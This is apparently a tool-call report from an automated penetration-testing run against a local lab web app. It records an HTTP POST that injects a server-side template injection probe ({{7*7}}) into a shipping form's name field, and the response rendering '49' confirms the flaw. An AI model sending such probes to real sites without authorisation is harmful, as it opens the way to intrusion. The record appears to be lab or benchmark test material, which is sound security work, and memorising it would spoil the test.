# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-1
- **Identifier**: ssti_probe_name_raw_packet
- **Call ID**: 3Ktbxf5YX5KptXFoLYGPkNkFNwI

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
keyword: "49"
method: POST
packet: |-
    POST /submit HTTP/1.1
    Host: 127.0.0.1:32869
    Content-Type: application/x-www-form-urlencoded
    Content-Length: 84

    name=%7B%7B7*7%7D%7D&email=john%40example.com&phone=1234567890&experience=5&license=DL12345
redirect-times: 3
show-request: "yes"
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: Packet (raw HTTP request)
[info] packet target: [POST] http://127.0.0.1:32869/submit (https=false)
[info] request packet (208 bytes):
POST /submit HTTP/1.1
Host: 127.0.0.1:32869
Content-Type: application/x-www-form-urlencoded
Content-Length: 91

name=%7B%7B7*7%7D%7D&email=john%40example.com&phone=1234567890&experience=5&license=DL12345
[info] remote 127.0.0.1:32869 is open
[info] dns: 276ns, connect: 233.458µs, server: 6.300552ms, total: 17.785845ms
[info] response: HTTP/1.1 200 OK (body size: 1914)
[info] request packet [size:208] saved to /home/djx/yakit-projects/temp/http-request-4257348563.txt
[info] response packet [size:2090] saved to /home/djx/yakit-projects/temp/http-response-1527203202.txt
[info] response packet (2090 bytes):
HTTP/1.1 200 OK
Server: Werkzeug/3.1.8 Python/3.10.20
Date: Mon, 14 Dec 2026 03:21:00 GMT
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 1914

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Swift Shipping & Transport Inc.</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
    <link rel="stylesheet" href="/static/css/styles.css">
</head>
<body>
    <nav class="navbar navbar-expand-lg navbar-dark bg-dark">
        <div class="container-fluid">
            <a class="navbar-brand" href="/">Swift Shipping & Transport Inc.</a>
            <button class="navbar-toggler" type="button" data-bs-toggle="collapse" data-bs-target="#navbarNav" aria-controls="navbarNav" aria-expanded="false" aria-label="Toggle navigation">
                <span class="navbar-toggler-icon"></span>
            </button>
            <div class="collapse navbar-collapse" id="navbarNav">
                <ul class="navbar-nav">
                    <li class="nav-item">
                        <a class="nav-link" href="/">Home</a>
                    </li>
                    <li class="nav-item">
                        <a class="nav-link" href="/about">About Us</a>
                    </li>
                    <li class="nav-item">
                        <a class="nav-link" href="/application">Application Form</a>
                    </li>
                </ul>
            </div>
        </div>
    </nav>
    <div class="container mt-5">
        
    <div class="alert alert-success" role="alert" id="thankyou">
        Thank you 49 for your submission.
        <br>
        We will contact you shortly.
    </div>

    </div>
    <footer class="bg-dark text-white text-center py-3 mt-5">
        <p>© 2024 Swift Shipping & Transport Inc. All rights reserved.</p>
    </footer>
    <script src="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/js/bootstrap.bundle.min.js"></script>
</body>
</html>
[info] searching keyword pattern: 49
[info] keyword match:
  39 |     <div class="container mt-5">
  40 |         
  41 |     <div class="alert alert-success" role="alert" id="thankyou">
  42 >         Thank you 49 for your submission.
                          ^~~                   
  43 |         <br>
  44 |         We will contact you shortly.
  45 |     </div>

``````````

## STDERR

(empty)
